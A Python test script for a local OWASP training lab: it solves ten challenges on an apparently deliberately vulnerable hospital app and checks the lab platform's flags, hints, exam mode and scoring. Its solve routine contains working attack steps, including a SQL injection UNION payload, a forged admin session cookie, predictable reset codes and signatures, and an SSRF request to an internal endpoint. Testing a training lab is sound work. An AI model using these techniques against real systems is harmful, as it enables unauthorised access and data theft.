"""Solve all 10 OWASP challenges on the lab hospital, submit flags on the platform, check scoring.

usage: python terminal/owasp_playthrough.py http://localhost:8380 http://127.0.0.1:8370
"""
import base64
import hashlib
import json
import sys

import httpx

T, H = sys.argv[1].rstrip("/"), sys.argv[2].rstrip("/")
c = httpx.Client(base_url=T, timeout=30)
h = httpx.Client(base_url=H, timeout=30)
ok = fail = 0


def check(name, cond, extra=""):
    global ok, fail
    if cond:
        ok += 1; print("  ok  ", name)
    else:
        fail += 1; print("  FAIL", name, extra)


def solve():
    """Return {id: flag} by exploiting each endpoint the intended way."""
    f = {}
    f["a01"] = h.get("/ctf/a01/report", params={"role": "admin"}).json()["flag"]
    sess = h.get("/ctf/a02/login").json()["session"]
    data = json.loads(base64.urlsafe_b64decode(sess + "==="))
    data["role"] = "admin"
    forged = base64.urlsafe_b64encode(json.dumps(data).encode()).decode()
    f["a02"] = h.get("/ctf/a02/vault", params={"session": forged}).json()["flag"]
    f["a03"] = h.get("/ctf/a03/staff", params={"q": "zzz' UNION SELECT note,note FROM secret_notes-- -"}).json()["flag"]
    code = hashlib.md5("reset:admin".encode()).hexdigest()[:6]
    f["a04"] = h.get("/ctf/a04/activate", params={"user": "admin", "code": code}).json()["flag"]
    f["a05"] = h.get("/ctf/a05/debug").json()["flag"]
    f["a06"] = h.get("/ctf/a06/_fileop", params={"action": "legacy-export"}).json()["flag"]
    base = h.get("/ctf/a07/login").json()["sid"] - (int(__import__("time").time()) % 1000)  # recover 100000 anchor
    f["a07"] = h.get("/ctf/a07/account", params={"sid": 100000 - 7}).json()["flag"]
    cfg = "role=admin"
    sig = hashlib.md5(("integrity:" + cfg).encode()).hexdigest()
    f["a08"] = h.post("/ctf/a08/update", json={"config": cfg, "sig": sig}).json()["flag"]
    for ln in h.get("/ctf/a09/logs").text.splitlines():
        if "CLX{" in ln:
            f["a09"] = ln[ln.index("CLX{"):].split()[0]
    internal = H + "/ctf/a10/internal"
    f["a10"] = h.get("/ctf/a10/fetch", params={"url": internal}).json()["body"]["flag"]
    return f


# all challenges listed, nothing leaks a flag from the index
idx = h.get("/ctf").json()
check("hospital lists 10 OWASP challenges", len(idx["challenges"]) == 10 and "flag" not in json.dumps(idx))
flags = solve()
check("all 10 challenges solved to a flag", len(flags) == 10 and all(v.startswith("CLX{") for v in flags.values()), flags)
check("flags are all distinct", len(set(flags.values())) == 10)

# SSRF is lab-only
r = h.get("/ctf/a10/fetch", params={"url": "http://example.com/"})
check("SSRF refuses external hosts", r.status_code == 400 and "flag" not in r.text)
check("internal metadata flag when called by the server (127.0.0.1)", "flag" in h.get("/ctf/a10/internal").json())
check("internal metadata refuses a spoofed external client", "flag" not in h.get("/ctf/a10/internal", headers={"X-Forwarded-For": "8.8.8.8"}).text)

# platform: training mode
c.post("/owasp/start", json={"mode": "training"})
st = c.get("/owasp/state").json()
check("platform lists challenges without answers", len(st["challenges"]) == 10 and "flag" not in json.dumps(st))
check("hint hidden until requested", all(ch["hint"] is None for ch in st["challenges"]))
r = c.post("/owasp/submit", json={"flag": "CLX{0000000000000000}"}).json()
check("wrong flag rejected", r["ok"] is False)
r = c.post("/owasp/hint", json={"id": "a10"}).json()
check("hint revealed on request", any(ch["id"] == "a10" and ch["hint"] for ch in r["challenges"]))
for cid, fl in flags.items():
    c.post("/owasp/submit", json={"flag": fl})
st = c.get("/owasp/state").json()
check("all solved in training", len(st["solved"]) == 10)
# a10 hinted => 25*0.6=15 instead of 25 => total 150 - 10 = 140
check("hint costs points", st["score"] == round(st["total"] - 25 * 0.4, 1), (st["score"], st["total"]))
check("auto-finished + on scoreboard", st["finished"])
check("scoreboard records the run", any(e["solved"] == 10 for e in c.get("/owasp/state").json().get("scoreboard", [])))

# exam mode: no hints, start hidden, wrong costs points
c.post("/owasp/start", json={"mode": "exam"})
st = c.get("/owasp/state").json()
check("exam hides the start/where of unsolved", all(ch["start"] is None for ch in st["challenges"]) and not st["challenges"][0]["hint_available"])
check("exam forbids hints", c.post("/owasp/hint", json={"id": "a01"}).status_code == 400)
c.post("/owasp/submit", json={"flag": "CLX{0000000000000000}"})
c.post("/owasp/submit", json={"flag": flags["a01"]})
st = c.get("/owasp/state").json()
check("exam: wrong flag penalised", st["wrong"] == 1 and st["score"] == 10 - 2, st["score"])
check("exam: solved reveals its start", any(ch["id"] == "a01" and ch["start"] for ch in st["challenges"]))
check("page served with nav", "cxnav" in c.get("/owasp").text and "/owasp" in c.get("/").text)
print(f"\n{ok} ok, {fail} failed")
sys.exit(1 if fail else 0)
